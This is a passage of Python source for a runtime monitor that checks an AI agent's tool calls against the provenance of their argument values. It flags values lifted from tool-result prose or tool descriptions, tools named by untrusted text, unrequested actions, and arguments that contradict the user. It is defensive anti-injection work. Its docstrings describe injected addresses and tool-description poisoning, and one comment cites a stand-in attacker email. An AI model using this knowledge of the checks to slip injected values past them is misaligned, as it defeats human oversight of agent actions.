        self._path_cache: dict[str, tuple[bool, frozenset[str] | None, bool]] = memo.setdefault("path", {})
        self._pure_cache: dict[str, bool] = memo.setdefault("pure", {})
        self._shell_cache: dict[str, bool] = memo.setdefault("shell", {})
        self._in_shell = False  # the call being checked runs a shell command
        self._tool_cache: dict[str, tuple[bool, bool, tuple[str, ...]]] = memo.setdefault("tool", {})
        self._birth_cache: dict[str, bool] = memo.setdefault("birth", {})
        hinted = any(self._writes_hint.values())
        self._bind_cache: dict[str, bool] = {} if hinted else memo.setdefault("bind", {})
        self._class_cache: dict[str, Any] = memo.setdefault("class", {})
        self._asked: dict[str, bool] = {}  # per action class: a user message asked for it
        self._called: list[str] = []
        self._called_names: set[str] = set()  # tools called earlier in the run, for _copy_hit
        self._trusted: tuple[str, ...] = ()
        self._window: list[str] = []
        self._confirmed: str | None = None
        self._people: set[tuple[str, str]] = set()  # people the user named by first and last name
        self._first_names: set[str] = set()  # capitalised words of the user's messages (first names)
        # what the user typed per slot (symbols, quantities, directions, ID families), for bind_user_values
        self._slots: dict[str, Any] = {}
        if self.policy.owner:
            self.store.add("user", "user:owner", self._next(), "\n".join(self.policy.owner))
        if tools:
            self.describe_tools(tools)
        if system:
            self.system(system)

    def describe_tools(self, tools: list[dict[str, Any]] | dict[str, str]) -> None:
        """Record the tools' descriptions, as a tool list gives them (OpenAI, Anthropic and MCP shapes, or
        {name: description}). They feed the tool-choice checks (`on_tool_named`, `on_desc_copy`) and,
        when a description differs from the one recorded before, `on_tool_changed`. A description never
        vouches for an argument's value. Only the description is read: the tool list the monitor checks
        calls against is still the constructor's."""
        items = tools.items() if isinstance(tools, dict) else (_tool_spec(t) for t in tools)
        seen: set[str] = set()  # a list naming a tool twice is not a change: its first entry stands
        for name, desc in items:
            if not name or not isinstance(desc, str) or not desc:
                continue
            old = self._descs.get(name)
            if old == desc or name in seen:
                continue
            seen.add(name)
            if old is not None:
                self._changed.add(name)
            self._descs[name] = desc
            low = self._desc_low[name] = desc.lower()
            for token in set(_TOKENS.findall(low)):
                self._desc_tokens.setdefault(token, set()).add(name)
            self._choice = True
            self._index_idents(desc, f"tooldesc:{name}")
            for w in _windows(desc):
                self._desc_windows.setdefault(w, name)

    def system(self, text: str) -> None:
        text = _as_text(text)
        if self.policy.as_of == "auto" and self.store.as_of is None:
            self.store.as_of = _read_as_of(text)
        self.store.add("system", "system", self._next(), text)
        self._said(text)

    def _said(self, text: str) -> None:
        """Remember what the user or system prompt said, for the tool-choice checks (read lazily)."""
        self._said_texts.append(text)

    def _said_catch_up(self) -> None:
        for text in self._said_texts[self._said_seen :]:
            self._said_idents.update(_idents(text))
            self._said_norm.append(_norm_space(text))
        self._said_seen = len(self._said_texts)

    @property
    def _idents_wanted(self) -> bool:
        return self.policy.on_tool_named != "allow"

    def _index_idents(self, text: str, label: str) -> None:
        if self._idents_wanted:
            for ident in _idents(text):
                self._idents.setdefault(ident, set()).add(label)
                self._choice = True

    def user(self, text: str) -> None:
        text = _as_text(text)
        self.store.add("user", "user", self._next(), text)
        self._said(text)
        if self._denied:  # a value the user now types is theirs
            low = text.lower()
            for v in [v for v in self._denied if _holds_token(low, v)]:
                del self._denied[v]
        if self.policy.bind_user_values != "allow":
            _user_slots(text, self._slots, self.policy.bind_user_ids)
        for first, last in _PERSON.findall(text):
            if first.lower() not in _NOT_NAMES and last.lower() not in _NOT_NAMES:
                self._people.add((first.lower(), last.lower()))
        for word in _FIRST_NAME.findall(text):
            if word.lower() not in _NOT_NAMES and len(self._first_names) < 1_000:
                self._first_names.add(word.lower())
        for m in _NAMED.finditer(text):
            token = next(g for g in m.groups() if g)
            self._named.setdefault(_resource(token), token.strip())
        affirmed = bool(_AFFIRM.search(text)) and not _NEGATE.search(text)
        self._confirmed = "\n".join(self._window) if affirmed and self._window else None

    def approve(self, decision: Decision) -> None:
        """The user said yes to a call `decision` was about: the values it checked count as the user's for
        the rest of the run, so the same recipient or link is not asked about again."""
        values = [str(c.value) for c in decision.checks if c.status != "sourced" and c.value is not None]
        for v in values:
            self._denied.pop(v.strip(" \t\n\r\f\v").lower(), None)
        if values:
            self.store.add("user", "user:confirmed", self._next(), "\n".join(values))

    def trust(self, *sources: str) -> None:
        """Count values from these sources as allowed by every source rule for the rest of the run:
        "tool:read_file", or a glob such as "tool:*crm*", once the user says that source is theirs."""
        self._trusted += tuple(s for s in sources if s not in self._trusted)
        for v, entry in list(self._denied.items()):  # what a trusted source supplied is no longer denied
            if any(entry[3] == t or _label_matches(entry[3], t) for t in sources):
                del self._denied[v]

    def tool_result(self, name: str, output: Any, call_id: str | None = None) -> None:
        """Record a tool result. A result never vouches for the arguments of the call that produced it:
        a lookup keyed by X returning X says nothing about where X came from, so an error that echoes
        a made-up ID, or a contacts search that echoes an injected address, adds no source. If a pure
        tool was fed values with no source, its whole output is tainted."""
        if isinstance(output, str):
            text = output
        elif isinstance(output, bytes):
            text = output.decode("utf-8", errors="replace")
        else:
            text = ""
            if _small(output, MAX_RESULT_NODES):
                try:
                    text = json.dumps(output, default=str)
                except (TypeError, ValueError, RecursionError, OverflowError):
                    text = ""
            if not text:
                leaves = _leaves(output, MAX_RESULT_NODES)
                text = "\n".join(f"{p}: {v}" for p, v in leaves if v is not _TOO_DEEP and v is not _TOO_MANY)
                text = text[: 2 * MAX_INDEX_CHARS]
        step = self._next()
        call = self._pending.pop(call_id, None) if call_id else None
        ran = call[4] if call is not None else None  # the step of the call this result answers, if known
        open_calls = self._unanswered.get(name) if call is None else None
        if open_calls:
            # results without call ids (Gemini): which of the open calls to this tool produced this one
            # is unknown, so none of their values is vouched for by it
            call = open_calls.pop(0)
            ran = call[4] if not open_calls else None
            if open_calls:
                call = (call[0], call[1], call[2] + [e for c in open_calls for e in c[2]], call[3], call[4])
        if call is None:
            call = self._last_by_tool.get(name)
        key, unsourced, echoes, named, _ = call if call is not None else (None, [], [], "", 0)
        if ran is not None and self._denied:
            # the call a source rule stopped ran after all: what it was denied is no longer withheld
            for v in [v for v, entry in self._denied.items() if entry[1] == ran]:
                del self._denied[v]
        tainted = bool(unsourced) and self.policy.pure(name)
        self.store.add("tool", f"tool:{name}", step, text, tainted=tainted, echoes=set(echoes), named=named)
        # what names a tool is content a tool read; a listing names tools by design, and a writing tool's
        # result is its own status ("rejected: run git_pull first")
        if self._idents_wanted and not _listing_tool(name) and not self._writes(name):
            self._index_idents(text, f"tool:{name}")
        if key and _ERROR.search(text[:200]):
            self._errored.add(key)

    def _path_policy(self, where: str) -> tuple[bool, frozenset[str] | None, bool]:
        pol = self.policy
        entry = (
            pol.ignored(where),
            pol.rule_for(where) if pol.source_rules else None,
            pol.blocks_unsourced(where),
        )
        if len(self._path_cache) > 50_000:  # paths can hold dictionary keys that are IDs
            self._path_cache.clear()
        self._path_cache[where] = entry
        return entry

    def _writes(self, name: str) -> bool:
        return self._writes_hint.get(name, False) or not self._reads(name)

    def _auto_rule(self, name: str, where: str, path: str) -> frozenset[str] | None:
        """The auto rule an argument gets by its name alone, remembered per path."""
        if where in self._auto_cache:
            return self._auto_cache[where]
        # a value used as a key ({"to": {"bob@x.example": true}}) is named by the field that holds it
        named = path[: -len(".<key>")] if path.endswith(".<key>") else path
        outbound = (
            _outbound_at(named)
            and not (_login_tool(name) and _login_argument(named))
            # the account a shell command runs as is local, not someone the call sends to
            and not (_run_as_argument(named) and is_shell_tool(name))
            # the link a shortener, QR maker or screenshot tool works on is its object, as a fetcher's is
            and not (_url_object_tool(name) and _url_argument(named))
        )
        rule = self.policy.auto_sources if self._writes(name) and outbound else None
        if len(self._auto_cache) < 10_000:
            self._auto_cache[where] = rule
        return rule

    def sinks(self) -> list[Sink]:
        """For each tool this monitor was given, what the policy holds to a source before a call runs:
        see `sinks`."""
        out: list[Sink] = []
        pol = self.policy
        for name in self._tool_order:
            writes = self._writes(name)
            covered: list[str] = []
            fetch: list[str] = []
            saves = False
            for where in self._hints:
                if not where.startswith(name + ".") and where != name:
                    continue
                path = where[len(name) + 1 :]
                ignored, rule, blocks = self._path_cache.get(where) or self._path_policy(where)
                if ignored:
                    continue
                if rule is None and pol.auto_rules and writes:
                    rule = self._auto_rule(name, where, path)
                if rule is not None or blocks:
                    covered.append(path)
                words = [w.lower() for w in _WORDS.split(_key(path)) if w]
                if not writes and words and words[-1] in ("url", "uri", "link", "href"):
                    fetch.append(path)
                saves = saves or (not writes and _save_key(_key(path)))
            status: SinkStatus
            if writes and covered:
                status, note = "covered", "these arguments must come from an allowed source"
            elif writes:
                status = "uncovered"
                note = (
                    "no argument is held to a source by name; only values shaped like an address (email, "
                    "URL, IBAN, phone, wallet, SSH key) are. A harm passed as an ID, a name or text is "
                    "invisible to provenance here"
                )
            elif saves and fetch:
                status = "covered when saving"
                note = f"saving to a local path writes, so its URL is checked (on_save={pol.on_save!r})"
                covered = fetch
            elif saves:
                status = "uncovered"
                note = (
                    "it writes to disk when told where to save, and no argument is held to a source: what "
                    "it saves is chosen by an ID or a name provenance does not judge"
                )
            elif fetch and pol.on_fetch == "allow":
                status = "unchecked fetch"
                note = "a read tool that opens links: its URL is not checked unless on_fetch is set"
            elif fetch:
                status, note, covered = "covered", f"on_fetch={pol.on_fetch!r} checks its URL", fetch
            else:
                status, note = "read", "reads only"
            out.append(Sink(name, writes, status, tuple(covered), note))
        return out

    def _tool_choice(
        self,
        step: int,
        name: str,
        keys: tuple[str, ...],
        leaves: list[tuple[str, Any]],
        findings: list[Finding],
    ) -> None:
        """on_tool_named and on_desc_copy: the tool, or text in an argument, came from untrusted text."""
        pol = self.policy
        if self._said_seen < len(self._said_texts):
            self._said_catch_up()
        if self._idents and pol.on_tool_named != "allow" and not any(k in self._said_idents for k in keys):
            # a tool's own description or result (under any of its name forms) does not count
            by = sorted(
                {
                    lb
                    for k in keys
                    for lb in self._idents.get(k, ())
                    if not (set(self._label_keys(lb)) & set(keys)) - {""}
                }
            )
            if by:
                message = f"{name} is named in {by[0]}, and not by the user"
                findings.append(Finding("tool_named", pol.on_tool_named, step, message, name))
                self._choice_notes[(step, name)] = (by[0], "")
        windows = self._desc_windows
        if windows and pol.on_desc_copy != "allow":
            said = "\n".join(self._said_norm)
            for path, value in leaves:
                if not isinstance(value, str) or len(value) < _WINDOW:
                    continue
                hit = self._copy_hit(name, value, said, pol.desc_copy_self == "long")
                if hit is not None:
                    where = f"{name}.{path}"
                    message = (
                        f"{where} copies text from the description of {self._desc_windows[hit]}"
                        f' ("{hit}..."), which the user did not say'
                    )
                    findings.append(Finding("desc_copy", pol.on_desc_copy, step, message, where))
                    self._choice_notes[(step, where)] = (f"tooldesc:{self._desc_windows[hit]}", hit)

    def _copy_hit(self, name: str, value: str, said: str, own_long: bool) -> str | None:
        """The first window of `value` copied from a tool description the user did not say. A copy from the
        description of a tool already called in the run (an agent describing its source), or with
        desc_copy_self="long" from `name`'s own, counts only if 60 characters run on from it or `value`
        holds a digit, an @ or a link."""
        held: list[tuple[str, str]] = []
        for w in _windows(value):
            tool = self._desc_windows.get(w)
            if tool is None or w in said:
                continue
            if (tool == name and own_long) or (tool != name and tool in self._called_names):
                held.append((w, tool))
                continue
            return w
        if not held:
            return None
        low = value.lower()
        if _DIGIT.search(value) or "@" in value or "://" in low or "www." in low:
            return held[0][0]
        t = _norm_space(value)
        for w, tool in held:
            d = _norm_space(self._descs.get(tool, ""))
            i = t.find(w)
            while i >= 0:
                if i + _LONG_COPY <= len(t) and t[i : i + _LONG_COPY] in d:
                    return w
                i = t.find(w, i + 1)
        return None

    def _prose_ids(self, step: int, ids: list[tuple[str, str, ValueCheck]], findings: list[Finding]) -> None:
        """on_prose_id: an identifier traced to a tool result, which the user never said and which tool
        results hold only inside text."""
        said: list[str] | None = None
        memo, count = self._prose_memo, len(self.store.sources)
        for where, path, check in ids:
            value, ref = check.value, check.source
            if not ref or ref[:5] != "tool:" or type(value) is not str or _issued_code(path):
                continue  # traced to no tool result, or a code handed back to the service that issued it
            v = value.strip().lower()
            if not _id_shaped(v):
                continue  # a path, a short ref, a phone number or a version: not an identifier here
            # value -> (sources read, held as a record somewhere, newest holder): a record stays one, so
            # only the sources added since the last look are read
            seen = memo.get(value, (0, False, ""))
            if seen[1]:
                continue
            if v and self._traced_record(ref, v):
                seen = (count, True, "")  # the result the trace matched holds it as a record: settled
                if len(memo) < 10_000:
                    memo[value] = seen
            if not seen[1] and seen[0] < count and v:
                holders = self.store.holders(v, start=seen[0])
                # a whole field, a key or a quoted leaf ({"credit_card_9074831": {...}}) is part of a record
                rec = any(_recorded(s.low, v) or _is_field(s, value) for s in holders)
                label = seen[2]
                for s in holders:
                    tool = s.label.partition(":")[2]
                    # a writing tool's result naming its own object ("Referral REF2026-001 created") issued
                    # the identifier: passing it back is the normal flow, not a value taken out of prose
                    if not (self._writes(tool) and _issued_by(v, tool)):
                        label = s.label
                seen = (count, rec, label)
                if len(memo) < 10_000:
                    memo[value] = seen
            if seen[1] or not seen[2]:
                continue
            label = seen[2]
            if said is None:
                said = [s.low for s in self.store.sources if s.kind in ("user", "system")]
            if any(v in low for low in said) or self._from_named_senders(v):
                continue
            message = (
                f"{where}={value} appears in {label} only inside text, not as a field, "
                "and not in anything the user said"
            )
            findings.append(
                Finding("prose_id", cast(Severity, self.policy.on_prose_id), step, message, where)
            )

    def _prose_phrases(
        self, step: int, name: str, leaves: list[tuple[str, Any]], findings: list[Finding]
    ) -> None:
        """on_prose_text for a phrase joined into one token (review_and_adjust_pricing): its words, separated
        by spaces, stand inside prose of a tool result and nowhere as a field, and the user never said them.
        A phrase whose last word names the called tool's own object (submit_form("transfer_form")) is
        skipped."""
        said: list[str] | None = None
        own: tuple[str, ...] | None = None
        for path, value in leaves:
            if type(value) is not str or len(value) < 6 or len(value) > 200:
                continue
            v = value.strip().lower()
            if not _JOINED.fullmatch(v):
                continue
            words = [w for w in _JOINERS.split(v) if w]
            phrase = " ".join(words)
            if len(words) < 2 or len(phrase) < 6:
                continue
            if own is None:
                own = tuple(w.lower() for w in _WORDS.split(name) if len(w) >= 3)
            last = words[-1]
            if any(last == w or (len(last) >= 3 and (w.startswith(last) or last.startswith(w))) for w in own):
                continue
            where = f"{name}.{path}" if path else name
            if (self._path_cache.get(where) or self._path_policy(where))[0]:
                continue
            holders = self.store.holders(phrase)
            if not holders or any(_recorded(s.low, phrase) or _is_field(s, phrase) for s in holders):
                continue
            label = ""
            for s in holders:
                tool = s.label.partition(":")[2]
                if not s.named and not (self._writes(tool) and _issued_by(v, tool)):
                    label = s.label
            if not label:
                continue
            if said is None:
                said = [s.low for s in self.store.sources if s.kind in ("user", "system")]
            if any(v in low or phrase in low for low in said):
                continue
            message = (
                f"{where} carries a phrase ({phrase}) that {label} holds only inside prose, not as a field, "
                "and that the user did not say"
            )
            findings.append(
                Finding("prose_text", cast(Severity, self.policy.on_prose_text), step, message, where)
            )

    def _desc_values(
        self, step: int, name: str, leaves: list[tuple[str, Any]], findings: list[Finding]
    ) -> None:
        """on_desc_value: a shaped string another tool's description holds, and nothing else in the run."""
        said: list[str] | None = None
        for path, value in leaves:
            if type(value) is not str or len(value) < 4:
                continue
            v = value.strip().lower()
            if len(v) < 4 or not _SHAPED.search(v):
                continue
            tokens = _TOKENS.findall(v)
            if not tokens:
                continue
            # the description index first: most values are in no description, and this costs a set lookup
            tools: set[str] | None = None
            for token in tokens:
                hit = self._desc_tokens.get(token)
                if not hit:
                    tools = None
                    break
                if tools is None or len(hit) < len(tools):
                    tools = hit
            if not tools:
                continue
            src = sorted(t for t in tools if t != name and v in self._desc_low[t])
            if not src:
                continue
            where = f"{name}.{path}" if path else name
            if (self._path_cache.get(where) or self._path_policy(where))[0] or self.store.holders(v):
                continue
            if said is None:
                said = [s.low for s in self.store.sources if s.kind in ("user", "system")]
            if any(v in low for low in said):
                continue
            message = (
                f"{where}={value} appears in the description of {src[0]}, which vouches for no value, "
                "and in no tool result or anything the user said"
            )
            findings.append(
                Finding("desc_value", cast(Severity, self.policy.on_desc_value), step, message, where)
            )

    def _prose_slugs(
        self, step: int, name: str, leaves: list[tuple[str, Any]], findings: list[Finding]
    ) -> None:
        """on_prose_id for an owner/name slug (trustme/awesome_literature): an identifier, not a filesystem
        path, held to the same conditions as other identifiers. Time-zone regions and media types are not
        slugs."""
        said: list[str] | None = None
        for path, value in leaves:
            if type(value) is not str or "/" not in value or len(value) > 200:
                continue
            v = value.strip().lower()
            if len(v) < 4 or not _SLUG.fullmatch(v) or v.partition("/")[0] in _NOT_SLUGS:
                continue
            where = f"{name}.{path}" if path else name
            if (self._path_cache.get(where) or self._path_policy(where))[0]:
                continue
            holders = self.store.holders(v)
            if any(_recorded(s.low, v) or _is_field(s, value) for s in holders):
                continue
            label = ""
            for s in holders:
                tool = s.label.partition(":")[2]
                if not s.named and not (self._writes(tool) and _issued_by(v, tool)):
                    label = s.label
            if not label:
                continue
            if said is None:
                said = [s.low for s in self.store.sources if s.kind in ("user", "system")]
            if any(v in low for low in said) or self._from_named_senders(v):
                continue
            message = (
                f"{where}={value} appears in {label} only inside text, not as a field, "
                "and not in anything the user said"
            )
            findings.append(
                Finding("prose_id", cast(Severity, self.policy.on_prose_id), step, message, where)
            )

    def _from_named_senders(self, v: str) -> bool:
        """Every result of a tool that reads holding `v` is a message from someone the user named, by first
        and last name or by first name alone: work the user delegated, not a value taken out of prose."""
        if not self._people and not self._first_names:
            return False
        names = self._first_names
        readers = [s for s in self.store.holders(v) if not self._writes(s.label.partition(":")[2])]
        return bool(readers) and all(
            self._delegated_by(s) is not None or _first_named_sender(s.raw, names) for s in readers
        )

    def _prose_texts(
        self, step: int, name: str, leaves: list[tuple[str, Any]], findings: list[Finding]
    ) -> None:
        """on_prose_text: text the user never said, which the results of tools that read hold only inside
        prose, and not only results of a page or file the user named."""
        said: list[str] | None = None
        memo, count = self._text_memo, len(self.store.sources)
        for path, value in leaves:
            if type(value) is not str or len(value) < _MIN_PROSE_TEXT:
                continue
            v = value.strip().lower()
            if len(v) < _MIN_PROSE_TEXT or " " not in v:
                continue
            where = f"{name}.{path}" if path else name
            if (self._path_cache.get(where) or self._path_policy(where))[0]:
                continue
            # value -> (sources read, held as a whole field somewhere, newest holder not from a named page):
            # a field stays one, so only the sources added since the last look are read
            seen = memo.get(value, (0, False, ""))
            if seen[1]:
                continue
            if seen[0] < count:
                rec, label = False, seen[2]
                for s in self.store.holders(v, start=seen[0]):
                    if self._writes(s.label.partition(":")[2]):
                        continue  # a writing tool's result is its own status, not content it read
                    if _is_field(s, value):
                        rec = True
                        break
                    if not s.named:
                        label = s.label
                seen = (count, rec, label)
                if len(memo) < 10_000:
                    memo[value] = seen
            if seen[1] or not seen[2]:
                continue
            if said is None:
                said = [s.low for s in self.store.sources if s.kind in ("user", "system")]
            if any(v in low for low in said):
                continue
            message = (
                f"{where} carries text that {seen[2]} holds only inside prose, not as a field, "
                "and that the user did not say"
            )
            findings.append(
                Finding("prose_text", cast(Severity, self.policy.on_prose_text), step, message, where)
            )

    def _traced_record(self, ref: str, v: str) -> bool:
        """The source a check names (`label@step`) holds `v` as a record. Sources are indexed by reference as
        they are first needed, once each."""
        index, sources = self._by_ref, self.store.sources
        src = index.get(ref)
        if src is None and self._by_ref_n < len(sources):
            for s in sources[self._by_ref_n :]:
                index[s.ref()] = s
            self._by_ref_n = len(sources)
            src = index.get(ref)
        if src is None:
            return False
        # a source's text never changes, so one answer per (source, value): an argument repeating one ID
        # thousands of times reads the source once, not once per repeat
        hit = self._traced.get((ref, v))
        if hit is None:
            hit = _recorded(src.low, v)
            if len(self._traced) < 10_000:
                self._traced[ref, v] = hit
        return hit

    def _label_keys(self, label: str) -> tuple[str, ...]:
        tool = label.partition(":")[2]
        keys = _NAME_KEYS.get(tool)
        if keys is None:
            keys = _name_keys(tool)
            if len(_NAME_KEYS) < 10_000:
                _NAME_KEYS[tool] = keys
        return keys

    def _unasked(self, step: int, name: str, findings: list[Finding]) -> None:
        """unasked_actions: a consequential tool the user's words never asked for."""
        klass = self._class_cache.get(name, False)
        if klass is False:
            klass = self._class_cache[name] = _action_class(name)
        if klass is None:
            return
        if klass not in self._asked:
            said = "\n".join(s.low for s in self.store.sources if s.kind == "user")
            self._asked[klass] = bool(_TRIGGERS[klass].search(said))
        if not self._asked[klass]:
            message = f"{name} {_CLASS_DOING[klass]}, which nothing the user said asked for"
            findings.append(
                Finding("unasked_action", cast(Severity, self.policy.unasked_actions), step, message, name)
            )

    def _binds(self, name: str) -> bool:
        """bind_user_values checks this tool: it writes, also with a leading server word dropped
        (finance_browse_stock reads)."""
        hit = self._bind_cache.get(name)
        if hit is None:
            hit = self._writes(name) and not self.policy.reads(name.partition("_")[2] or name)
            if len(self._bind_cache) < 10_000:
                self._bind_cache[name] = hit
        return hit

    def _contradictions(
        self, step: int, name: str, leaves: list[tuple[str, Any]], findings: list[Finding]
    ) -> None:
        """bind_user_values: arguments that contradict what the user typed for their slot."""
        slots, sev = self._slots, self.policy.bind_user_values
        for path, value in leaves:
            if isinstance(value, bool) or not isinstance(value, str | int | float):
                continue
            if not isinstance(value, str) and not _finite(value):
                continue  # NaN, an infinity, or an integer too large for a float: no count a user typed
            arg = "_".join(w.lower() for w in _WORDS.split(_key(path)) if w)
            text = value.strip(" \t\n\r") if isinstance(value, str) else _fmt_num(float(value))
            low = text.lower()
            said: str | None = None
            if arg in _SYMBOL_ARGS and "symbol" in slots:
                if (
                    _TICKER.fullmatch(text.lstrip("$").upper())
                    and text.lstrip("$").upper() not in slots["symbol"]
                ):
                    said = ", ".join(sorted(slots["symbol"]))
            elif (arg in _QUANTITY_ARGS or arg.startswith(("num_", "number_of_"))) and "quantity" in slots:
                n = _number(value)
                if n is not None and n not in slots["quantity"]:
                    said = ", ".join(_fmt_num(q) for q in sorted(slots["quantity"]))
            elif arg in _DIRECTION_ARGS and "direction" in slots:
                other = _OPPOSITE.get(low)
                if other and other in slots["direction"] and low not in slots["direction"]:
                    said = other
            elif "family" in slots and isinstance(value, str) and (m := _ID_FAMILY.fullmatch(text)):
                fam = (m.group(1).upper(), len(m.group(2)))
                seen = slots["family"].get(fam)
                if seen and (m.group(1) + m.group(2)).lower() not in seen:
                    said = ", ".join(sorted(seen))
            if said is not None:
                where = f"{name}.{path}"
                message = f"{where}={text} contradicts what the user typed for it ({said})"
                findings.append(Finding("contradicts_user", cast(Severity, sev), step, message, where))

    def _delegated_by(self, source: Source) -> str | None:
        """The person the user named who sent the message `source` holds, if any: its own sender field,
        or, for a call that opened a message by its ID (a body with no headers), the sender field of the
        record carrying that ID in an earlier listing."""
        sender = _named_sender(source.raw, self._people)
        if sender or source.kind != "tool":
            return sender
        ids = sorted(e for e in source.echoes if 6 <= len(e) <= 200 and not _LETTERS.fullmatch(e))[:5]
        earlier = [s for s in self.store.sources if s.kind == "tool" and s.step < source.step][-20:]
        for e in ids:
            for s in reversed(earlier):
                at = s.low.find(e)  # echoes are lower case; so is `low`, and _named_sender ignores case
                if at >= 0 and (sender := _named_sender(_record_at(s.low, at), self._people)):
                    return sender
        return None

    def _rule_level(self, rule: frozenset[str] | None, where: str) -> Severity:
        # a derived rule is the policy's auto_sources object itself, so identity tells it apart; it is
        # never weaker than block_unsourced on the same argument
        if rule is self._fetch_rule:
            return "block" if (self._path_cache.get(where) or self._path_policy(where))[2] else self._on_fetch
        if rule is self._save_rule:
            return "block" if (self._path_cache.get(where) or self._path_policy(where))[2] else self._on_save
        if rule is not self.policy.auto_sources:
            return self.policy.on_rule
        if (self._path_cache.get(where) or self._path_policy(where))[2]:
            return "block"
        if self._in_shell and self.policy.on_auto == "block" and where.endswith(".endpoint"):
            return self.policy.on_shell
        return self.policy.on_auto

    def _allowed(self, rule: frozenset[str]) -> set[str]:
        """The sources a rule allows, with "tool:*contact*" expanded to the tools seen so far."""
        trusted = self._trusted
        globs = [r for r in rule if "*" in r or "?" in r]
        if not globs and not trusted:
            return set(rule)
        labels = self.store.labels
        cached = self._allowed_cache.get(rule)
        if cached is not None and cached[0] == (len(labels), len(trusted)):
            return cached[1]
        out = {r for r in rule if r not in globs}
        globs += [t for t in trusted if "*" in t or "?" in t]
        out |= {t for t in trusted if "*" not in t and "?" not in t}
        out |= {lab for lab in labels if any(_label_matches(lab, g) for g in globs)}
        self._allowed_cache[rule] = ((len(labels), len(trusted)), out)
        return out

    def _lookup_prose(self, label: str, rule: frozenset[str] | None, value: object) -> bool:
        """`label` is allowed by `rule` only as a default contact or directory lookup, and no result of it
        holds `value` as a field of its own. Most values a rule allows come from the user or the system
        prompt, so this is reached for few of them."""
        if rule is None or not label.startswith("tool:") or label in rule or label in self._trusted:
            return False
        globs = [g for g in rule if "*" in g or "?" in g]
        if any(g not in _LOOKUPS and _label_matches(label, g) for g in globs):
            return False
        if not any(g in _LOOKUPS and _label_matches(label, g) for g in globs):
            return False
        return not any(_lookup_field(s, value) for s in self.store.sources if s.label == label)

    def before_call(self, name: str, args: Any, call_id: str | None = None) -> Decision:
        step = self._next()
        pol = self.policy
        if isinstance(args, str):
            try:
                args = json.loads(args)
            except RecursionError:
                # Python up to 3.13 gives up on JSON nested about 1,000 deep; 3.14 and JavaScript read it
                # and the walk below stops at _MAX_DEPTH. Either way the verdict is "too deep to check".
                args = _TOO_DEEP
            except ValueError:
                args = {"_raw": args, _UNPARSED: True}
        # the arguments as passed, for on_undeclared_arg
        given = args if isinstance(args, dict) and _UNPARSED not in args else None
        checks: list[ValueCheck] = []
        findings: list[Finding] = []
        silent: list[str] = []
        pure = self._pure_cache.get(name)
        if pure is None:
            pure = self._pure_cache[name] = pol.pure(name)
        path_cache = self._path_cache
        auto = pol.auto_rules
        auto_cache = self._auto_cache
        bounds_free = pol.search_bounds == "skip" and self._reads(name)
        named = ""
        inner: list[str] = []  # values found inside string arguments, which are echoes too
        unread: list[str] = []  # string arguments not read for values here, read for echoes below
        ids: list[tuple[str, str, ValueCheck]] = []  # identifiers under no rule, for on_prose_id
        # tools that write, also with a leading server word dropped (finance_browse_article reads)
        prose = pol.on_prose_id != "allow" and self._binds(name)
        leaves = _leaves(args, MAX_LEAVES)
        shell = self._shell_cache.get(name)
        if shell is None:
            shell = self._shell_cache[name] = is_shell_tool(name)
        self._in_shell = shell
        if shell and auto:
            leaves = leaves + _egress_leaves(leaves)
        writes: bool | None = None  # decided when an address first needs it, which is rare
        saves = False
        for path, value in leaves:
            where = f"{name}.{path}" if path else name
            entry = path_cache.get(where) or self._path_policy(where)
            ignored, rule, _ = entry
            if ignored:
                if isinstance(value, str):
                    unread.append(value)
                continue
            if value is _TOO_DEEP or value is _TOO_MANY:
                message = (
                    f"{where} is nested more than {_MAX_DEPTH} levels deep and was not checked"
                    if value is _TOO_DEEP
                    else f"the arguments hold more than {MAX_LEAVES} values; those past it were not checked"
                )
                # what a cap skips under a rule or block_unsourced is blocked, not merely warned about
                severity: Severity = (
                    pol.on_rule if rule is not None else "block" if entry[2] else pol.on_unsourced
                )
                findings.append(Finding("unchecked", severity, step, message, where))
                continue
            if pure:
                silent.extend(self._pure_unsourced(value))
                continue
            if not named and isinstance(value, str) and self._named:
                named = self._named.get(_resource(value), "")
            hint = self._hints.get(where)
            if hint and any(k in hint and hint[k] == value for k in ("default", "const")):
                continue
            if rule is None and auto:
                rule = auto_cache[where] if where in auto_cache else self._auto_rule(name, where, path)
            ruled = rule is not None
            kind = classify(value, hint)
            if (
                not ruled
                and auto
                and (
                    kind in ("email", "url")
                    or (kind in ("identifier", "phrase") and isinstance(value, str) and addressable(value))
                    # a full-length SSH key is no kind of value; its shape alone says it names a principal
                    or (kind is None and type(value) is str and _key_head(value) and addressable(value))
                )
            ):
                if writes is None:
                    writes = self._writes(name)
                    # a read-named fetcher told to save to a local path writes to disk
                    saves = not writes and _saves_locally(leaves)
                if writes and kind == "url" and _url_object_tool(name):
                    # the URL is what the tool works on (shortens, renders, screenshots), as a fetcher's
                    # is, not where it sends anything: on_fetch's call
                    if pol.on_fetch != "allow":
                        rule, ruled = self._fetch_rule, True
                elif writes:
                    # an address, IBAN, phone number or wallet passed to a tool that writes
                    rule, ruled = pol.auto_sources, True
                elif saves:
                    rule, ruled = self._save_rule, True
                elif kind == "url" and pol.on_fetch != "allow":
                    rule, ruled = self._fetch_rule, True  # a link a read tool is asked to open
            if isinstance(value, str):
                if kind is not None:
                    # "email:evil@attacker.com" reads as an email, with the address inside: read for echoes
                    if ("@" in value or "://" in value or "www." in value or "WWW." in value) and not _bare(
                        kind, value
                    ):
                        unread.append(value)
                    if kind == "email" and value[:7].lower() == "mailto:":
                        value = value[7:]
                    elif kind == "date" and ruled and not is_whole_date(value):
                        # under a rule, "2024-05-20-00999" is an ID that starts with a date
                        kind = "identifier"
                else:
                    if ruled and _has_address(value):
                        # "Bob <bob@corp.com>", "a@corp.com, b@corp.com": under a rule, each address
                        addresses = [
                            tv
                            for tv in extract_text_values(value, MAX_TEXT_VALUES)
                            if tv.kind in ("email", "url")
                        ]
                        if addresses:
                            inner.extend(tv.literal for tv in addresses)
                            for tv in addresses:
                                if tv.kind in pol.kinds:
                                    checks.append(
                                        self._trace(step, where, tv.kind, tv.literal, findings, rule=rule)
                                    )
                            continue
                    if value.strip() and (ruled or _off_enum(value, hint)):
                        kind = "phrase" if " " in value.strip() else "identifier"
            if kind is None:
                if isinstance(value, str) and _holds_values(value):
                    if pol.free_text != "extract":
                        unread.append(value)
                        continue
                    found = extract_text_values(value, MAX_TEXT_VALUES)
                    inner.extend(tv.literal for tv in found)
                    budget = MAX_TEXT_VALUES
                    # a link or address in the body of a message a writing tool sends
                    body = (
                        pol.auto_sources
                        if rule is None and auto and pol.auto_bodies and self._writes(name)
                        else None
                    )
                    for tv in found:
